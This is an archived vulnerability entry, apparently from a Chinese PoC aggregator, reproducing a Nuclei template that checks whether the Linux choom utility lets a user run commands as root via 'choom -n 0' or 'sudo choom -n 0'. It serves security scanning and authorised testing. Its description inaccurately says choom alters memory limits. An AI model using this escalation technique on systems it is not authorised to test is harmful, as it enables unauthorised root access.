---
title: 'privesc-choom: choom - Privilege Escalation'
cve: ''
severity: 高危
type: ''
vendor: ''
product: choom
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/code/privilege-escalation/linux/binary/privesc-choom.yaml
biupoc_url: https://poc.biu.life/ti/ANy58h3Gsu2Ndw8oKIZBV1za3AEjuznSTEykiVC6lvlEFSvVAD2B7o1Pmfd1g2MLrbsH3mWw4phRMfRXG6U
references:
- https://mygit.osfipin.com/release/139076779
- https://nuclei-templates.com/vulnerability/dast/
- https://www.piwheels.org/logs/0000/1146/3624.txt
- https://github.com/projectdiscovery/nuclei-templates/blob/main/code/privilege-escalation/linux/binary/privesc-choom.yaml
- https://www.elastic.co/guide/en/security/8.19/privilege-escalation-via-suid-sgid.html
---

# privesc-choom: choom - Privilege Escalation

> 数据来源：[BiuPoC](https://poc.biu.life/ti/ANy58h3Gsu2Ndw8oKIZBV1za3AEjuznSTEykiVC6lvlEFSvVAD2B7o1Pmfd1g2MLrbsH3mWw4phRMfRXG6U) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：choom
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

choom is a command-line utility in Linux that allows users to change the memory limits of a process. It can be used for privilege escalation by manipulating the memory limits of a process to gain elevated privileges.

## PoC

```yaml
id: privesc-choom

info:
  name: choom - Privilege Escalation
  author: daffainfo
  severity: high
  description: |
    choom is a command-line utility in Linux that allows users to change the memory limits of a process. It can be used for privilege escalation by manipulating the memory limits of a process to gain elevated privileges.
  reference:
    - https://gtfobins.github.io/gtfobins/choom/
  metadata:
    verified: true
    max-request: 3
  tags: code,linux,choom,privesc,local

self-contained: true
code:
  - engine:
      - sh
      - bash
    source: |
      whoami

  - engine:
      - sh
      - bash
    source: |
      choom -n 0 whoami

  - engine:
      - sh
      - bash
    source: |
      sudo choom -n 0 whoami

    matchers-condition: and
    matchers:
      - type: word
        part: code_1_response
        words:
          - "root"
        negative: true

      - type: dsl
        dsl:
          - 'contains(code_2_response, "root")'
          - 'contains(code_3_response, "root")'
        condition: or
# digest: 4a0a00473045022100833eb5a918f652c92c428b4a145d56a977ebe77c462fe2ad15f32d8ccb009933022032f5d3ea80e0145f31ee80aa91f0efb26e3a7a9ba25165ae72d3938d314e597b:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_privesc-choom-choom-privilege-escalation.yaml`](../../pocs/2025/2025_privesc-choom-choom-privilege-escalation.yaml)


## 参考链接

- https://mygit.osfipin.com/release/139076779
- https://nuclei-templates.com/vulnerability/dast/
- https://www.piwheels.org/logs/0000/1146/3624.txt
- https://github.com/projectdiscovery/nuclei-templates/blob/main/code/privilege-escalation/linux/binary/privesc-choom.yaml
- https://www.elastic.co/guide/en/security/8.19/privilege-escalation-via-suid-sgid.html
